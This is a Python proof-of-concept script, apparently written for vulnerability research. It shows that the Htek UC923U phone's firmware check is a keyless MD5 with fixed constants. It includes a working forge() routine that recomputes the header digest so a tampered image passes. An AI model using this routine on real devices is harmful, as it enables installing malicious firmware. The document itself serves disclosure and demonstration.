#!/usr/bin/env python3
"""Keyless-MD5 firmware "integrity" check of the Htek UC923U (hl_common_file_check in /bin/voip).

Usage: python3 forge_rom_md5.py <fw923.rom>

Reproduces the vendor check on the stock image, then shows that an attacker-modified
image passes the same check once the 16-byte digest stored in its own header is
recomputed.  The two constants are the .data blobs that the vendor code memcpy()s over
header[4..7] and header[0x3F0..0x3FF] before hashing (voip 0xCA37C0 / 0xCA37C4).
Nothing here is secret: there is no key and no signature.
The input file is only read.
"""
import hashlib
import struct
import sys

C4 = bytes.fromhex("bcbccaf5")                           # voip .data 0xCA37C0
C16 = bytes.fromhex("b2cecafd09cac7b7f1ccf9caac09b7e2")  # voip .data 0xCA37C4
MD5_OFF = 0x3F0                                          # digest field of the 1 KiB ROM header
TAMPER_OFF = 0x210000                                    # inside the squashfs rootfs of the image


def vendor_md5(buf):
    b = bytearray(buf)
    b[4:8] = C4
    b[MD5_OFF:MD5_OFF + 16] = C16
    return hashlib.md5(bytes(b)).digest()


def check(buf):
    return vendor_md5(buf) == bytes(buf[MD5_OFF:MD5_OFF + 16])


def forge(buf):
    b = bytearray(buf)
    b[MD5_OFF:MD5_OFF + 16] = vendor_md5(b)
    return bytes(b)


def main():
    rom = open(sys.argv[1], "rb").read()
    size = struct.unpack(">I", rom[0:4])[0] * 2
    print("image             : %s" % sys.argv[1].split("/")[-1])
    print("size              : %d bytes (header[0:4] BE32 x 2 = %d, match=%s)"
          % (len(rom), size, size == len(rom)))
    print("version @0x3E0    : %s" % rom[0x3E0:0x3F0].split(b"\0")[0].decode())
    print("stored MD5 @0x3F0 : %s" % rom[MD5_OFF:MD5_OFF + 16].hex())
    print("computed MD5      : %s" % vendor_md5(rom).hex())
    print("stock image       : hl_common_file_check -> %s" % ("PASS" if check(rom) else "FAIL"))
    tampered = bytearray(rom)
    tampered[TAMPER_OFF:TAMPER_OFF + 16] = b"ATTACKER-PAYLOAD"
    print("tampered image    : 16 payload bytes at 0x%X replaced -> hl_common_file_check -> %s"
          % (TAMPER_OFF, "PASS" if check(tampered) else "FAIL"))
    forged = forge(tampered)
    print("forged image      : digest recomputed by the attacker, written back to header[0x3F0]")
    print("forged stored MD5 : %s" % forged[MD5_OFF:MD5_OFF + 16].hex())
    print("forged image      : hl_common_file_check -> %s" % ("PASS" if check(forged) else "FAIL"))
    print("bytes differing from the stock image: %d" % sum(1 for a, b in zip(rom, forged) if a != b))


if __name__ == "__main__":
    main()
